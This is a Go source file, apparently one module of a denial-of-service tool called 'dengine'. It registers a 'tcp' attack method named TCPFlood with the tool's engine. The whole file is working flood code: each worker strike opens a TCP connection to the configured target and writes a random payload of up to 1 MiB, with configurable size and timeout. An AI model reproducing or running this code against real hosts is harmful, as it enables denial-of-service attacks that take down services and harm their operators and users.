package methods

import (
	"net"
	"sync/atomic"
	"time"

	"dengine/internal/engine"
	"dengine/internal/netutil"
)

func init() {
	engine.Register("tcp", false, func() engine.Attacker { return &TCPFlood{} })
}

// TCPFlood opens connections and sends a payload on each one.
type TCPFlood struct {
	addr    string
	payload []byte
	timeout time.Duration
	closed  atomic.Bool
}

func (t *TCPFlood) Setup(cfg *engine.Config) error {
	t.addr = netutil.JoinHostPort(cfg.Target, cfg.Port)
	size := clampInt(cfg.IntOpt("size", 1024), 1, 1<<20)
	t.payload = netutil.RandBytes(size)
	t.timeout = time.Duration(clampInt(cfg.IntOpt("timeout_ms", 2000), 50, 60000)) * time.Millisecond
	return nil
}

func (t *TCPFlood) Strike(wid int) (int, error) {
	if t.closed.Load() {
		return 0, net.ErrClosed
	}
	d := net.Dialer{Timeout: t.timeout}
	conn, err := d.Dial("tcp", t.addr)
	if err != nil {
		return 0, err
	}
	defer conn.Close()
	_ = conn.SetWriteDeadline(time.Now().Add(t.timeout))
	n, err := conn.Write(t.payload)
	if err != nil {
		return n, err
	}
	return n, nil
}

func (t *TCPFlood) Close() {
	t.closed.Store(true)
}
